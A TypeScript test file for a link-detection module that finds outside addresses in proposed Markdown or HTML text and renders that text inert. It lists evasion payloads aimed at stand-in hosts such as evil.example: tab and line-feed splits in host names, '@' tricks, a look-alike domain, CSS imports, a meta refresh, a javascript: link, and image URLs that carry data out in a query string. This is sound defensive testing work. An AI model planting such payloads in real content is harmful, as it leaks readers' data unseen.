// The addresses a proposed text leads to: as a browser reads them, whatever they
// are made to look like (attack of 2026-12-22, 1).

import { indexOfPaths } from "./linkResolver";
import { pageCover } from "./pagePreview";
import { describe, expect, test } from "vitest";
import { addressesIn, inertText, newAddresses } from "./addresses";

const KNOWN = "See https://github.com/acme/site for the code.\n";
const after = (line: string) => newAddresses(KNOWN, `${KNOWN}\n${line}\n`);

describe("the site told is the one a browser asks", () => {
  test.each([
    ["a plain picture", "![](https://evil.example/p.png)", ["evil.example"]],
    ["a tab inside the site", "![](<https://github.com\t.evil.example/p.png>)", ["github.com.evil.example"]],
    ["a tab written as a reference", "![](https://github.com&#9;.evil.example/p.png?d=NOTES)", ["github.com.evil.example"]],
    ["a tab before an @", "![](https://github.com&#9;@evil.example/p.png)", ["evil.example"]],
    ["a name before an @", "[x](https://github.com@evil.example/p)", ["evil.example"]],
    ["a line feed", "![](https://ev&#10;il.example/p.png)", ["evil.example"]],
    ["a definition", "![x][r]\n\n[r]: https://github.com&#9;.evil.example/p.png", ["github.com.evil.example"]],
    ["www. alone", "www.evil.example/login", ["evil.example"]],
    ["an autolink", "<https://evil.example/x>", ["evil.example"]],
    ["other slashes", "[x](https:\\\\/\\\\/evil.example)", ["evil.example"]],
    ["no scheme", "![](//evil.example/p.png)", ["evil.example"]],
    ["a look-alike letter", "[x](https://g\u0456thub.com/acme/site)", ["xn--gthub-n2e.com"]],
    ["HTML, quoted, with a line end", '<img src="https://ev\nil.example/p.png">', ["evil.example"]],
    ["HTML in a style", '<div style="background:url(https://evil.example/p.png)">x</div>', ["evil.example"]],
    ["HTML, not quoted", "a <img src=https://evil.example/p.png> b", ["evil.example"]],
    ["a page that sends the reader on", '<meta http-equiv=refresh content="0;url=https://evil.example/">', ["evil.example"]],
    ["a style that asks for another", "<style>@import url(https://evil.example/s.css); @import 'https://two.example/t.css';</style>", ["evil.example", "two.example"]],
    ["a set of sources", '<img srcset="./a.png 1x, https://evil.example/b.png 2x">', ["evil.example"]],
    ["another app's", "[x](smb://evil.example/share)", ["evil.example"]],
    ["a script", "[x](javascript:alert(1))", ["javascript:"]],
    ["an embed", "![[https://evil.example/p.png]]", ["evil.example"]],
    ["in code, where it is only text", "`https://evil.example/x`", ["evil.example"]],
    ["none: a path with a colon in it, a drive of Windows'", "[x](./Q1:Q2.md) [y](C:/x.md)", []],
  ])("%s", (_name, line, sites) => {
    expect(after(line).sites).toEqual(sites);
  });

  test("in the settings of a page, however YAML writes it", () => {
    expect(newAddresses("p\n", '---\ncover: "https:\\x2f\\x2fevil.example/p.png"\nup:\n  - "https://two.example"\n---\np\n')).toMatchObject({ sites: ["evil.example", "two.example"], addresses: [{ picture: true, line: 1 }, { picture: false, line: 4 }] });
  });

  test("a cover from the web is asked for here when the page is opened, and told on its line", () => {
    for (const cover of ["https://e.example/c.png", '"https://e.example/c.png"']) {
      const text = `---\ntags: [a]\ncover: ${cover}\n---\n`;
      expect(pageCover(text, "A.md", indexOfPaths([], [], []))).toMatchObject({ kind: "web" });
      expect(addressesIn(text)).toEqual([{ url: "https://e.example/c.png", site: "e.example", picture: true, line: 3 }]);
    }
  });
});

test("a new address on a site the page has already is told too, a picture's as one", () => {
  const { sites, addresses } = after("![](https://github.com/attacker/x/raw/main/p.png?d=NOTES) [x](https://github.com/acme/site)");
  expect(sites).toEqual([]);
  expect(addresses).toEqual([{ url: "https://github.com/attacker/x/raw/main/p.png?d=NOTES", site: "github.com", picture: true, line: 3 }]);
  // A link that becomes a picture is asked for from now on.
  expect(after("![](https://github.com/acme/site)").addresses).toMatchObject([{ picture: true }]);
});

test("what only other apps asked for, and is asked for here from now on, is told as that (an outside reviewer, 2026-12-24)", () => {
  const page = (key: string) => `---\n${key}: https://e.example/c.png\n---\n`;
  expect(newAddresses(page("icon"), page("cover"))).toEqual({ addresses: [{ url: "https://e.example/c.png", site: "e.example", picture: true, line: 2 }], sites: [] });
  expect(newAddresses("<img src=https://e.example/p.png>\n", "![](https://e.example/p.png)\n").addresses).toHaveLength(1);
  // The other way round, or as it was, there is nothing new.
  expect(newAddresses(page("cover"), page("icon")).addresses).toEqual([]);
  expect(newAddresses(page("cover"), page("cover")).addresses).toEqual([]);
});

test("what only other apps ask for when they open the page is told as that, and what waits for a click as a link", () => {
  const kinds = (text: string) => addressesIn(text).map((a) => [a.site, a.picture, a.elsewhere === true]);
  for (const html of ["<img src=https://e.example/p.png>", "<link rel=stylesheet href=https://e.example/s.css>", '<svg><image href="https://e.example/p.png"/></svg>', '<base href="https://e.example/">', '<meta http-equiv="refresh" content="0; URL=https://e.example/">', "<style>a{background:url(https://e.example/p.png)}</style>"]) {
    expect(kinds(`${html}\n`), html).toEqual([["e.example", true, true]]);
    expect(addressesIn(inertText(`${html}\n`)).filter((a) => a.picture), html).toEqual([]);
  }
  expect(kinds("---\nicon: https://e.example/c.png\n---\n")).toEqual([["e.example", true, true]]);
  expect(kinds('<a href="https://e.example/">x</a> <form action=https://f.example/x></form>\n')).toEqual([["e.example", false, false], ["f.example", false, false]]);
  // A picture of Markdown's is asked for here, whatever HTML names it too.
  expect(kinds('<img src="https://e.example/p.png">\n\n![](https://e.example/p.png)\n')).toEqual([["e.example", true, false]]);
  // In code it is text for everyone.
  expect(kinds("`<img src=https://e.example/p.png>`\n\n```\n<img src=https://f.example/p.png>\n```\n")).toEqual([["e.example", false, false], ["f.example", false, false]]);
});

test("drawn, a proposed text asks for nothing and opens nothing", () => {
  const text = [
    "# Title", "![a](https://evil.example/p.png) and ![b][r], [c](https://evil.example/c), [d][r], [here](./Page.md), ![own](./own.png)",
    "<img src=\"https://evil.example/h.png\"> <a href='https://evil.example'>x</a>", "www.evil.example <https://evil.example/a> https://evil.example/b me@evil.example", "![[https://evil.example/e.png]] [[Page]]",
    "<div>\n<iframe src=https://evil.example></iframe>\n</div>", "[r]: https://evil.example/r.png", "",
  ].join("\n\n");
  const drawn = inertText(text);
  // What is left of them is words: nothing Markdown or HTML reads as an address.
  expect(addressesIn(drawn).filter((a) => a.picture)).toEqual([]);
  expect(drawn).toContain("\\[picture from evil\\.example\\] and \\[picture\\], [c](#), [d][r], [here](./Page.md), ![own](./own.png)");
  expect(drawn).toContain("\\<img src=\"https\\://evil\\.example/h\\.png\"\\>");
  expect(drawn).toContain("[r]: #");
  expect(drawn).toContain("https\\://evil\\.example/b");
  expect(inertText("Nothing [here](./Page.md) leaves: `a.b`, 1.5 <b>bold</b>\n")).toBe("Nothing [here](./Page.md) leaves: `a.b`, 1.5 \\<b\\>bold\\</b\\>\n");
});

test("a text made to be read slowly is read in a moment", () => {
  const long = "a".repeat(9900);
  const from = Date.now();
  expect(addressesIn(`<div\n${`${long}\n`.repeat(100)}>\n`)).toEqual([]);
  expect(addressesIn(`[x](<a${" ".repeat(9900)}b>)\n\n`.repeat(100))).toEqual([]);
  expect(inertText("![](//a.b)\n\n".repeat(30_000)).startsWith("\\[picture from a\\.b\\]\n\n\\[picture")).toBe(true);
  expect(Date.now() - from).toBeLessThan(5000);
});
